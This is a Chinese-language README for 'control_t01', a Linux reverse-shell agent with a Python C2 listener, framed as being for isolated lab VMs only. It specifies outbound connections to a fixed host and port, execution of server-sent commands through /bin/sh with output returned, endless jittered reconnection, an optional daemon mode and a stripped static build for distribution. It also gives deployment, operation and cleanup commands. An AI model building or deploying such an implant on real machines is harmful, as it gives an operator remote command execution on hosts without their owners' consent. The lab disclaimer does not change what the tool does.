# control_t01 — Linux reverse-shell agent (lab)

授权环境 / 隔离 VM 专用的出站反向 shell agent。默认目标 `10.10.10.20:4444` TCP，30 s 心跳，断线重连 2000 ms ± 500 ms 随机抖动，`/tmp/.kill` 存在即静默退出。不含持久化、不监听端口、不做混淆或反检测。

使用范围假设：只在你自己控制的隔离 VM / lab 网段内运行。

## 文件

| 文件 | 说明 |
|---|---|
| `control_t01.c` | agent 单文件源码（C，POSIX，无第三方依赖）|
| `Makefile` | `make` / `make re` / `make test` / `make clean` |
| `c2_server.py` | lab 端监听器，`--auto` 跑协议端到端自检，交互模式可手动下发命令 |
| `loopback_test.sh` | 全量回环测试（只用 127.0.0.1，从不连接 10.10.10.20）|
| `control_t01` | 已编译二进制（`make` 产物）|

## 编译

```bash
make                      # gcc -O2 -Wall -Wextra -Wshadow -o control_t01 control_t01.c
make re                   # 清理后重编
./control_t01 --self-test # 内置自检：抖动范围、帧编解码、kill switch
```

静态链接分发包：`gcc -O2 -static -s -o control_t01 control_t01.c`

## 行为清单

| 类别 | 具体行为 |
|---|---|
| 网络（出站）| `connect()` 到 `10.10.10.20:4444`（`-t/-p` 可覆盖）。无监听 socket，无 UDP，无 DNS 回连以外的解析。 |
| 网络（协议）| 每帧 `[type:1][len:u32 BE][payload]`，类型 `I` INFO / `H` 心跳 / `D` 数据 / `R` 结果 / `X` 退出。payload 上限 65536 字节。 |
| 网络（节奏）| 连接建立即发 1 帧 INFO；连接期间每 30 s 发 1 帧 `H` 心跳（`-H` 可调，下限 100 ms）；对端心跳只记录不回应。 |
| 网络（重连）| 任何断链 / 连接失败后等待 `2000 + U[-500,+500]` ms 再重连，无限重试。 |
| 进程 | `fork()` + `/bin/sh -c` 执行服务端下发的命令，子进程独立进程组；stdout/stderr 合流回传，结束发 `R` 帧 `rc=<code>`；`X` 帧 payload=`abort` 时 `SIGKILL` 当前进程组。 |
| 文件（读写）| 只读探测 `access("/tmp/.kill")`；单实例锁 `/tmp/.control_t01.lock`（`flock`，退出时删除）。 |
| 文件（可选日志）| 仅当 `/tmp/.control_t01-log` 存在时才追加写 `/tmp/.control_t01-cmd.log`（记录收到的命令与时间），默认关闭。 |
| 持久化 | **无**。不写 crontab / systemd / rc 文件 / shell profile，不重装自身，不守护化除非显式 `-d`。 |
| 环境变量 | 不读取也不改写。不修改 `PATH`、`LD_PRELOAD`、`HOME`。 |
| 反检测 | 无。无字符串加密、无 syscall 直调、无 sleep 抖动规避、无进程名伪装。 |
| 内存 / 磁盘 | 峰值内存与帧上限成正比（≤ 64 KB + 少量缓冲）；不落盘缓存；无 mmap 可执行页。 |
| 退出 | `/tmp/.kill` 出现（启动时或运行中，含重连等待期）、收到 `X` 帧、`SIGINT`/`SIGTERM`/`SIGHUP`、单实例锁冲突。均以 `exit(0)` 静默结束。 |

## 隔离 VM 测试步骤

在 attacker VM 与 target VM 之间建一个私有网段（例如 host-only / internal network），只在这两个 VM 之间互通。

1. **准备**：两台 VM 均为你自有；target 上装 `gcc`，attacker 上装 `python3`。给 target VM 拍一个快照，便于回滚。
2. **开通路径**：attacker VM 起监听 `python3 c2_server.py --listen 0.0.0.0:4444`。若先想验证 agent 的默认行为，把 `10.10.10.20` 指向 attacker VM 的静态 IP，或在测试时用 `-t` 指过去。
3. **端到端自检（推荐先做）**：在 attacker VM 上 `./c2_server.py --listen 127.0.0.1:4460 --auto`，另一终端 `./control_t01 -t 127.0.0.1 -p 4460 -v`。预期输出 `AUTO RESULT PASS`（INFO / 命令回显 / rc=0 / abort rc=137 / abort 后无输出）。
4. **主路径**：target VM 上 `./control_t01 -v`（默认指 `10.10.10.20:4444`），attacker VM 上 `./c2_server.py --listen <attacker-ip>:4444`。attacker 终端输入 `id` 回车，应看到 `DATA: uid=...` 和 `RESULT: rc=0`。
5. **心跳**：`./c2_server.py --listen 127.0.0.1:4460 --watch 65` 保持 65 s，预期日志里 ≥ 2 条 `HEARTBEAT`，间隔约 30 s。
6. **重连**：运行中在 attacker 上 Ctrl-C 关掉监听；agent 终端打印 `link down, reconnecting in <1500..2500> ms`；重启监听，agent 自动重连并发 INFO。重复 3 次，记录三组延迟确认抖动在 1500–2500 ms。
7. **kill switch（运行中）**：target VM 上 `touch /tmp/.kill`，2 s 内 agent 进程退出、无输出、`pgrep -f control_t01` 为空。
8. **kill switch（启动时）**：`touch /tmp/.kill && ./control_t01; echo rc=$?` → `rc=0` 且无任何输出。`rm -f /tmp/.kill` 恢复。
9. **单实例**：起两个 agent，第二个应立即 `exit(0)`，日志 `another control_t01 instance is already running`。
10. **收尾**：`make clean`（同时删除 `/tmp/.kill`、锁文件、可选日志），在 target VM 上执行 `ps aux | grep control_t01` 与 `ss -tunp | grep 4444` 确认无残留。

自动化：`bash loopback_test.sh`（或 `make loopback`）一次跑完上述 1、3、5、6、7、8、9，除心跳与重连外都在秒级完成，全程仅 127.0.0.1。退出码 0 = PASS。

## 清理 / 卸载

```bash
# 目标侧：先置 kill switch，再删文件
touch /tmp/.kill
pkill -f control_t01          # 若进程仍在（例如被 -d 守护化）
rm -f /tmp/.kill /tmp/.control_t01.lock \
      /tmp/.control_t01-log /tmp/.control_t01-cmd.log
rm -f /path/to/control_t01   # 部署时放的位置
ss -tunp | grep 4444         # 确认无残留连接
```

```bash
make clean                    # 编译目录 + /tmp 下相关状态文件一并清掉
```

因为不写持久化，清理只需杀进程 + 删二进制 + 删 `/tmp` 下的四个状态文件；重启 VM 即完全还原。

## 已验证

- `gcc -O2 -Wall -Wextra -Wshadow` 零警告；`--self-test` 7/7 PASS。
- `loopback_test.sh` 六阶段全 PASS：协议端到端（含 abort 杀进程组）、30 s 心跳、断线重连（抖动样本 2074 / 2413 ms 落在 1500–2500）、运行中 kill switch、启动时静默退出、单实例锁。
- ASan + UBSan 构建下同一套 auto 流程 PASS，无内存错误、无泄漏报告。
- 目标不可达时连续重连（样本 1990/1898/1761/2365 ms），等待期出现 `/tmp/.kill` 立即退出 rc=0。

caveat：`/tmp/.kill` 是进程间共享的全局开关，同机多实例会一起退出；需要区分时把路径改成从环境变量或编译期宏取。
